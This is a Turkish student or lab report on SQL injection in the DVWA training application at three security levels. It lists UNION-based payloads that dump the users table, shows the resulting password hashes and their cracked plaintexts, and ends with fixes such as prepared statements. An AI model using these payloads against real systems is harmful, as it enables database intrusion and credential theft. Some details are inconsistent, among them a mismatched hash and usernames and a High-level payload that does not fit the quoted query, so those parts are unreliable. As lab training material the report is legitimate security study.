# DVWA SQL Injection Saldırı Raporu

Bu rapor, DVWA (Damn Vulnerable Web Application) üzerinde Low, Medium ve High güvenlik seviyelerinde gerçekleştirilen SQL Injection testlerini kapsamaktadır.

-------------------

# Ortam Bilgileri
- Hedef Uygulama: DVWA (Damn Vulnerable Web Application)
- Güvenlik Seviyeleri: Low, Medium, High
- Araçlar: Burp Suite Community Edition, Web Tarayıcı (Proxy Burp Suite'e yönlendirilmiş), Inspect Element, Online MD5 Hash Cracker (crackstation)
- Test Tarihi: 2025-08-05

---

# SQL Injection – Low Seviye

## Tespit
- `Low` seviyesinde kullanıcıdan alınan `id` parametresi doğrudan sorguya eklenmektedir.
- Sorgu: 
  sql
  SELECT first_name, last_name FROM users WHERE user_id = '$id';
- Hiçbir girdi doğrulama veya kaçış mekanizması yoktur.

## Sömürü
1. `1' OR '1'='1` payload'u ile tüm kullanıcıların listelendiği doğrulandı.
2. `1' UNION SELECT NULL, database()--` ile veritabanı adı: **dvwa**
3. `1' UNION SELECT NULL, table_name FROM information_schema.tables WHERE table_schema='dvwa'--` ile tablolar: **users**, **guestbook**
4. `1' UNION SELECT NULL, column_name FROM information_schema.columns WHERE table_name='users'--` ile users kolonları listelendi.
5. `1' UNION SELECT user, password FROM users--` ile kullanıcılar ve parola hashleri elde edildi:

 User    Password (MD5 Hash)            
-----------------------------------------
 admin   5f4dcc3b5aa765d61d8327deb882cf99 
 gordon  be99a18c428cb38d5f260853678922e0 
 31337   8d3533d75ae2c3966d7e0d4fcc69216b 
 pablo   0d107d09f5bbe40cade3de5c71e9e9b7 
 smithy  5f4dcc3b5aa765d61d8327deb882cf99 

6. Hash kırma sonuçları:
 User    Şifre      
-------------------
 admin   password  
 gordon  abc123    
 31337   charley   
 pablo   letmein   
 smithy  password  

-------------------

# SQL Injection – Medium Seviye

## Tespit
- Medium seviyede input kutusu kaldırılarak dropdown listesi eklenmiştir.
- `mysql_real_escape_string()` kullanılmaktadır, ancak `$id` tırnaksız sorguya eklenmektedir:
  ```php
  $query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
  ```
- Tırnaksız parametre nedeniyle SQL Injection halen mümkündür.

### Sömürü
- Dropdown üzerinde Inspect ile `value` değiştirilmiştir:
  ```html
  <option value="1 or 1=1 UNION SELECT user, password FROM users#">...</option>
  ```
- Tüm kullanıcılar ve parola hashleri elde edilmiştir:

 User      Hash                              
---------------------------------------------
 admin     5f4dcc3b5aa765d61d8327deb882cf99  
 gordonb   e99a18c428cb38d5f260853678922e03  
 1337      8d3533d75ae2c3966d7e0d4fcc69216b  
 pablo     0d107d09f5bbe40cade3de5c71e9e9b7  
 smithy    5f4dcc3b5aa765d61d8327deb882cf99  

-------------------

# SQL Injection – High Seviye

## Tespit
- High seviyede `id` parametresi doğrudan GET yerine session üzerinden aktarılmaktadır.
- Ancak sorgu yapısı yine güvenli değildir:
  ```php
  $query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
  ```
- `id` parametresi Inspect ile manipüle edilebilmiştir.

### Sömürü
- Payload:
  ```
  1 UNION SELECT user, password FROM users#
  ```
- Sonuç:
 User      Hash                              
---------------------------------------------
 admin     5f4dcc3b5aa765d61d8327deb882cf99  
 gordonb   e99a18c428cb38d5f260853678922e03  
 1337      8d3533d75ae2c3966d7e0d4fcc69216b  
 pablo     0d107d09f5bbe40cade3de5c71e9e9b7  
 smithy    5f4dcc3b5aa765d61d8327deb882cf99  

-------------------

#  Değerlendirme
- Low, Medium ve High seviyelerde SQL Injection yapılabilmiştir.
- Medium ve High seviyelerinde giriş alanlarının değiştirilmiş olması güvenliği sağlamamaktadır.

-------------------

# Öneriler
- Parametreli Sorgular (Prepared Statements) kullanılmalı.
- Kullanıcı girdileri tip kontrolünden geçirilmeli.
- `mysql_real_escape_string()` tek başına güvenlik sağlamaz.
- Session üzerinden gelen parametreler dahil tüm veriler doğrulanmalı.

-------------------


# Hazırlayan
**Ad Soyad:** Ahmet Yasin YILMAZ  
**Tarih:** 05.08.2025  
**Araçlar:** Kali Linux – DVWA  